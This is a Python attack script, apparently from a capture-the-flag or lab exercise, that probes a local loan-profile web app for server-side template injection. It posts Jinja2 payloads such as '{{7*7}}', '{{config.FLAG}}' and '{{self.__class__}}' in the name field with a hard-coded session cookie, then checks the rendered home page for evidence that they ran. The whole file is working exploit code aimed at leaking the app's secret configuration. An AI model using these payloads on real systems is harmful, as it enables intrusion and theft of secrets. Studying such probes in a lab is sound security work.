import requests

TARGET = "http://127.0.0.1:32789"
PROFILE_URL = TARGET + "/profile"
HOME_URL = TARGET + "/home"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}

BASE_FIELDS = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def submit_multipart(name_value):
    """Submit via multipart/form-data with name as file field"""
    data = BASE_FIELDS.copy()
    files = {"name": (None, name_value)}
    try:
        r1 = requests.post(PROFILE_URL, data=data, files=files, cookies=COOKIE, allow_redirects=False, timeout=10)
        status = r1.status_code
        if status == 302:
            r2 = requests.get(HOME_URL, cookies=COOKIE, timeout=10)
            body = r2.text
            # Check for rendered SSTI
            has_49 = ">49<" in body or "> 49 <" in body
            # Extract Welcome message
            import re
            m = re.search(r'Welcome\s+(.+?)\s+Doe', body)
            welcome = m.group(1) if m else "NO_MATCH"
            return status, len(body), has_49, welcome, body[:500]
        return status, len(r1.text), False, "", r1.text[:500]
    except Exception as e:
        return None, None, False, "", str(e)

print("[*] Testing multipart/form-data SSTI rendering on name field...")
tests = [
    ("baseline", "John"),
    ("calc", "{{7*7}}"),
    ("config_flag", "{{config.FLAG}}"),
    ("if_true", "{% if 1==1 %}RENDERED{% endif %}"),
    ("for_loop", "{% for i in [1,2,3] %}{{i}}{% endfor %}"),
    ("self_class", "{{self.__class__}}"),
    ("lipsum", "{{lipsum}}"),
    ("request_url", "{{request.url}}"),
]

for name, val in tests:
    status, length, has_49, welcome, snippet = submit_multipart(val)
    disp_snippet = snippet.replace('\n', ' ')[:100] if snippet else ""
    print(f"  {name:<15} -> status={status} len={length} has49={has_49} welcome='{welcome[:60]}'")
    if has_49 or (welcome != "NO_MATCH" and welcome != "John" and "{{" not in welcome and "{%" not in welcome):
        print(f"    [!!!] POSSIBLE RENDER! welcome='{welcome}'")
        print(f"    Snippet: {disp_snippet}")

# Also test with name as regular form field but Content-Type forced to multipart
print("\n[*] Testing mixed: name as text field in multipart...")
try:
    data = BASE_FIELDS.copy()
    data["name"] = "{{7*7}}"
    # Send as multipart but name is a regular field
    r1 = requests.post(PROFILE_URL, data=data, cookies=COOKIE, allow_redirects=False, 
                       headers={"Content-Type": "multipart/form-data; boundary=----WebKitFormBoundary"}, timeout=10)
    print(f"  Mixed multipart -> status={r1.status_code} len={len(r1.text)}")
except Exception as e:
    print(f"  Mixed multipart -> ERROR: {e}")

print("\n[*] Done.")
